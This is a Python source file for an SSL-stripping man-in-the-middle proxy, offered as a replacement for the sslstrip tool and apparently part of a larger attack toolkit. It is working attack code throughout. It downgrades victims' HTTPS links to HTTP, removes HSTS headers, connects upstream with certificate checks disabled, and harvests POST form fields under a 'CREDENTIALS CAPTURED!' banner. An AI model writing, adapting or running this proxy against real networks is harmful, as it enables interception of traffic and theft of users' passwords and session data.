#!/usr/bin/env python3
"""
Simple SSL stripping proxy implementation in pure Python.
Alternative to sslstrip tool when not available.
"""

import socket
import select
import ssl
import re
import sys
import os
from threading import Thread
from urllib.parse import urlparse

# Add parent directory to path for imports
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from src.utils.logger import get_logger

logger = None


class SSLStripProxy:
    """Simple SSL stripping proxy"""

    def __init__(self, listen_port=10000, verbose=True):
        self.listen_port = listen_port
        self.verbose = verbose
        self.running = False
        self.ssl_context = ssl.create_default_context()
        self.ssl_context.check_hostname = False
        self.ssl_context.verify_mode = ssl.CERT_NONE

    def start(self):
        """Start the proxy server"""
        global logger
        logger = get_logger() if logger is None else logger

        self.running = True

        # Create listening socket
        self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.server_socket.bind(('0.0.0.0', self.listen_port))
        self.server_socket.listen(5)

        print(f"[+] SSL Stripping proxy listening on port {self.listen_port}")
        logger.attack("SSL strip proxy started", port=self.listen_port)

        try:
            while self.running:
                # Accept client connection
                readable, _, _ = select.select([self.server_socket], [], [], 1.0)

                if readable:
                    client_socket, client_addr = self.server_socket.accept()
                    if self.verbose:
                        print(f"[*] Connection from {client_addr[0]}:{client_addr[1]}")

                    # Handle in separate thread
                    thread = Thread(target=self.handle_client, args=(client_socket, client_addr))
                    thread.daemon = True
                    thread.start()

        except KeyboardInterrupt:
            print("\n[*] Stopping proxy...")
        finally:
            self.server_socket.close()

    def handle_client(self, client_socket, client_addr):
        """Handle client connection"""
        try:
            # Receive HTTP request from client
            request_data = b""
            client_socket.settimeout(5.0)

            while True:
                chunk = client_socket.recv(4096)
                if not chunk:
                    break
                request_data += chunk

                # Check if we have complete headers
                if b"\r\n\r\n" in request_data:
                    break

            if not request_data:
                client_socket.close()
                return

            # Parse request
            request_str = request_data.decode('utf-8', errors='ignore')
            lines = request_str.split('\r\n')

            if not lines:
                client_socket.close()
                return

            # Extract request line
            request_line = lines[0]
            method, path, version = request_line.split(' ', 2)

            # Extract Host header
            host = None
            for line in lines[1:]:
                if line.lower().startswith('host:'):
                    host = line.split(':', 1)[1].strip()
                    break

            if not host:
                client_socket.close()
                return

            # Determine if this should be HTTPS
            use_https = self.should_use_https(host, path)

            if self.verbose:
                protocol = "HTTPS" if use_https else "HTTP"
                print(f"[*] {method} {protocol}://{host}{path}")

            # Connect to server
            server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            server_socket.settimeout(10.0)

            # Parse host and port
            if ':' in host:
                server_host, server_port = host.rsplit(':', 1)
                server_port = int(server_port)
            else:
                server_host = host
                server_port = 443 if use_https else 80

            # Connect
            server_socket.connect((server_host, server_port))

            # Wrap in SSL if needed
            if use_https:
                server_socket = self.ssl_context.wrap_socket(
                    server_socket,
                    server_hostname=server_host
                )

            # Forward request to server
            server_socket.sendall(request_data)

            # Receive response from server
            response_data = b""
            while True:
                try:
                    chunk = server_socket.recv(4096)
                    if not chunk:
                        break
                    response_data += chunk
                except socket.timeout:
                    break

            # Modify response (strip HTTPS references)
            modified_response = self.strip_https(response_data, host)

            # Check for POST data (credentials)
            if method == "POST" and b"=" in request_data:
                self.log_post_data(host, path, request_data)

            # Send response to client
            client_socket.sendall(modified_response)

        except Exception as e:
            if self.verbose:
                print(f"[-] Error handling client: {e}")
            logger.error("Error in proxy", error=str(e))

        finally:
            try:
                client_socket.close()
            except:
                pass
            try:
                server_socket.close()
            except:
                pass

    def should_use_https(self, host, path):
        """Determine if we should use HTTPS to connect to server"""
        # Always use HTTPS to actual servers (we strip it for the client)
        # This is a simple implementation - in reality would check redirects
        return True

    def strip_https(self, response_data, host):
        """Strip HTTPS references from response"""
        try:
            # Find where body starts
            header_end = response_data.find(b"\r\n\r\n")
            if header_end == -1:
                return response_data

            headers = response_data[:header_end]
            body = response_data[header_end + 4:]

            # Modify headers
            headers_str = headers.decode('utf-8', errors='ignore')

            # Remove HSTS header
            headers_lines = []
            for line in headers_str.split('\r\n'):
                if not line.lower().startswith('strict-transport-security'):
                    headers_lines.append(line)

            headers_str = '\r\n'.join(headers_lines)

            # Modify body (strip HTTPS links)
            body_str = body.decode('utf-8', errors='ignore')

            # Replace https:// with http://
            body_str = re.sub(r'https://', 'http://', body_str, flags=re.IGNORECASE)

            # Log stripped URLs
            https_urls = re.findall(r'http://([^\s<>"\']+)', body_str)
            if https_urls and self.verbose:
                print(f"[*] Stripped HTTPS from {len(https_urls)} URLs")

            # Reconstruct response
            modified_response = headers_str.encode('utf-8') + b"\r\n\r\n" + body_str.encode('utf-8')
            return modified_response

        except Exception as e:
            if self.verbose:
                print(f"[-] Error stripping HTTPS: {e}")
            return response_data

    def log_post_data(self, host, path, request_data):
        """Log POST data (potential credentials)"""
        try:
            request_str = request_data.decode('utf-8', errors='ignore')

            # Find POST body
            body_start = request_str.find('\r\n\r\n')
            if body_start == -1:
                return

            body = request_str[body_start + 4:]

            # Parse POST data
            post_data = {}
            for pair in body.split('&'):
                if '=' in pair:
                    key, value = pair.split('=', 1)
                    post_data[key] = value

            if post_data:
                print("\n" + "="*70)
                print("[!] CREDENTIALS CAPTURED!")
                print("="*70)
                print(f"Host: {host}")
                print(f"Path: {path}")
                print("POST Data:")
                for key, value in post_data.items():
                    print(f"  {key} = {value}")
                print("="*70 + "\n")

                logger.capture("Credentials captured",
                              host=host,
                              path=path,
                              data=post_data)

        except Exception as e:
            if self.verbose:
                print(f"[-] Error logging POST data: {e}")

    def stop(self):
        """Stop the proxy"""
        self.running = False


def main():
    """Main function"""
    import argparse
    import os

    parser = argparse.ArgumentParser(description='Simple SSL Stripping Proxy')
    parser.add_argument('--port', '-p', type=int, default=10000, help='Listen port')
    parser.add_argument('--quiet', '-q', action='store_true', help='Quiet mode')
    args = parser.parse_args()

    # Check for root
    if os.geteuid() != 0:
        print("[-] This script requires root privileges!")
        sys.exit(1)

    print("\n" + "="*70)
    print("Simple SSL Stripping Proxy")
    print("="*70)
    print(f"Listen Port: {args.port}")
    print("="*70 + "\n")

    proxy = SSLStripProxy(listen_port=args.port, verbose=not args.quiet)

    try:
        proxy.start()
    except KeyboardInterrupt:
        print("\n[*] Shutting down...")
        proxy.stop()


if __name__ == '__main__':
    import os
    main()
